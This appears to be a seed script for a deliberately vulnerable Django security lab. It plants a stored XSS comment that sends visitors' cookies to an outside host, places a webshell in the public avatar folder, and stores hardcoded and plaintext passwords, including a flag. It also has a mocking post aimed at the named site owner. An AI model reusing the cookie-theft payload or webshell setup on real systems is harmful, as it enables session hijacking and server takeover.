import os
import shutil

from django.conf import settings
from django.contrib.auth import get_user_model
from django.core.management.base import BaseCommand

from accounts.models import OperatorProfile
from board.models import Comment, Post
from demo_records.models import DemoCustomer
from operator_panel.models import AuditLog
from portfolio.models import Project, SiteLink
from uploads.models import UploadRecord

User = get_user_model()

# 운영자 계정
OPERATOR_ID = "operator"
OPERATOR_PW = "operator123!"

# 가상 고객: (이름, 이메일, 연락처, 메모, 평문 비밀번호)
CUSTOMERS = [
    ("김민준", "minjun.kim@example.test", "010-0000-0001", "VIP 등급(가상).", "flag{4lph4_m4l3_0h_ju$ung}"),
    ("이서연", "seoyeon.lee@example.test", "010-0000-0002", "뉴스레터 거부(가상).", "seoyeon#pw"),
    ("박도윤", "doyun.park@example.test", "010-0000-0003", "결제 보류(가상).", "doyun-1234"),
    ("최지우", "jiwoo.choi@example.test", "010-0000-0004", "내부 시연용 메모(가상).", "jiwoo!secret"),
    ("정하은", "haeun.jung@example.test", "010-0000-0005", "주소 변경 이력(가상).", "haeun-pass9"),
    ("강시우", "siwoo.kang@example.test", "010-0000-0006", "쿠폰 의심(가상).", "siwoo_pw!"),
    ("윤수아", "sua.yoon@example.test", "010-0000-0007", "테스트 계정(가상).", "sua-0007"),
    ("임지호", "jiho.lim@example.test", "010-0000-0008", "가상 데이터.", "jiho!pw2020"),
]

# 프로젝트: (제목, 요약, 설명, 기술)
PROJECTS = [
    ("실시간 대시보드", "실시간 모니터링", "지표를 실시간으로 보여주는 프로젝트(가상).", "React, Django", "https://demo.example.test/dashboard"),
    ("추천 시스템 PoC", "추천 엔진", "행동 로그 기반 추천 PoC(가상).", "Python, PostgreSQL", "https://demo.example.test/recsys"),
    ("보안 실습 포털", "취약점 재현 환경", "이 사이트가 그 결과물입니다(가상).", "Django, PostgreSQL", "https://demo.example.test/seclab"),
]

# 샘플 게시글 제목
MOCK_TITLE = "오주성 포트폴리오 사이트 대학생한테 다 털렸죠?ㅋㅋㅋㅋㅋ"

# 샘플 게시글 본문
MOCK_BODY = "알파메일인척 하더니 부러웠는데 꼴좋다"

# 공지글 샘플 댓글 (HTML 엔티티로 저장된 텍스트)
FAILED_XSS_COMMENT = "&lt;scirpt&gt;alert(&#39;xss&#39;)&lt;/script&gt;"

# 업로드 샘플 파일 (avatars/webshell.cgi)
WEBSHELL_NAME = "webshell.cgi"
WEBSHELL_URL = "/media/avatars/" + WEBSHELL_NAME

# 세션 탈취 데모 댓글(저장형 XSS) — 초기화해도 유지
SESSION_THEFT_AUTHOR = "임*훈"
SESSION_THEFT_IP = "192.168.13.5"
SESSION_THEFT_BODY = (
    "<script>new Image().src='https://dryingho.com/steal?c='"
    "+encodeURIComponent(document.cookie);</script>\n"
    "<h1> 역시 알파메일 오주성 </h1>"
)

# 운영자 프로필 아바타(시드) — 초기화해도 유지
AVATAR_SEED_FILE = "seed_avatar.jpg"


class Command(BaseCommand):
    help = "실습 초기 데이터를 만든다 (여러 번 실행해도 안전)"

    def handle(self, *args, **options):
        # 1) 운영자 계정
        operator, created = User.objects.get_or_create(
            username=OPERATOR_ID,
            defaults={"is_staff": True, "email": "operator@example.test"},
        )
        if created:
            operator.set_password(OPERATOR_PW)
            operator.save()

        profile, _ = OperatorProfile.objects.get_or_create(user=operator)
        if profile.bio == "":
            profile.display_name = "오주성"
            profile.bio = "백엔드/보안에 관심 많은 대학생 개발자입니다."
            profile.save()

        # 프로필 아바타 시드 (초기화해도 유지)
        av_src = os.path.join(str(settings.BASE_DIR), "example_payload", AVATAR_SEED_FILE)
        if os.path.exists(av_src):
            av_dir = os.path.join(str(settings.MEDIA_ROOT), "avatars")
            os.makedirs(av_dir, exist_ok=True)
            shutil.copyfile(av_src, os.path.join(av_dir, AVATAR_SEED_FILE))
            if str(profile.avatar) != "avatars/" + AVATAR_SEED_FILE:
                profile.avatar = "avatars/" + AVATAR_SEED_FILE
                profile.save()

        # 2) 프로젝트
        order = 0
        for title, summary, desc, tech, link in PROJECTS:
            Project.objects.get_or_create(
                title=title,
                defaults={"summary": summary, "description": desc, "tech": tech, "link": link, "order": order},
            )
            order += 1

        # 3) 메인 페이지 링크
        links = [
            ("resume", "이력서/소개 보기", "/about/"),
            ("github", "GitHub", "https://example.test/ohjuseong"),
        ]
        for key, label, url in links:
            SiteLink.objects.get_or_create(
                key=key, defaults={"label": label, "url": url}
            )

        # 4) 게시글
        notice, _ = Post.objects.get_or_create(
            title="[공지] 포트폴리오 사이트 오픈",
            defaults={"body": "방문 감사합니다. 피드백은 게시판에 남겨주세요.",
                      "author_name": "운영자", "is_notice": True},
        )
        # 공지글 샘플 댓글을 남긴다.
        Comment.objects.get_or_create(
            post=notice, body=FAILED_XSS_COMMENT,
            defaults={"author_name": "guest", "ip_address": "203.0.113.7"},
        )

        # 세션 탈취 데모 댓글 (초기화해도 유지)
        Comment.objects.get_or_create(
            post=notice, author_name=SESSION_THEFT_AUTHOR, body=SESSION_THEFT_BODY,
            defaults={"ip_address": SESSION_THEFT_IP},
        )
        Post.objects.get_or_create(
            title=MOCK_TITLE,
            defaults={
                "body": MOCK_BODY,
                "author_name": "unknown",
                "is_scenario_clue": True,
            },
        )

        # 5) 가상 고객
        for name, email, phone, memo, pw in CUSTOMERS:
            DemoCustomer.objects.get_or_create(
                email=email,
                defaults={"name": name, "phone": phone,
                          "sensitive_memo": memo, "lab_plaintext_password": pw},
            )

        # 6) 업로드 샘플 파일 배치 + 기록 생성
        #    (1) webshell.cgi 를 avatars/ 에 배치
        #    (2) UploadRecord + AuditLog 기록 생성
        src = os.path.join(str(settings.BASE_DIR), "example_payload", WEBSHELL_NAME)
        dst_dir = os.path.join(str(settings.MEDIA_ROOT), "avatars")
        os.makedirs(dst_dir, exist_ok=True)
        dst = os.path.join(dst_dir, WEBSHELL_NAME)
        if os.path.exists(src):
            shutil.copyfile(src, dst)
        UploadRecord.objects.get_or_create(
            stored_name=WEBSHELL_NAME,
            defaults={"operator": OPERATOR_ID, "original_name": WEBSHELL_NAME,
                      "content_type": "application/x-httpd-cgi",
                      "size": os.path.getsize(dst) if os.path.exists(dst) else 0,
                      "served_url": WEBSHELL_URL, "is_executable_candidate": True},
        )
        AuditLog.objects.get_or_create(
            action="avatar_upload", target=WEBSHELL_NAME,
            defaults={"actor": OPERATOR_ID, "new_value": WEBSHELL_URL,
                      "user_agent": "python-requests/2.31.0"},
        )

        self.stdout.write("seed 완료 (운영자: %s / %s)" % (OPERATOR_ID, OPERATOR_PW))
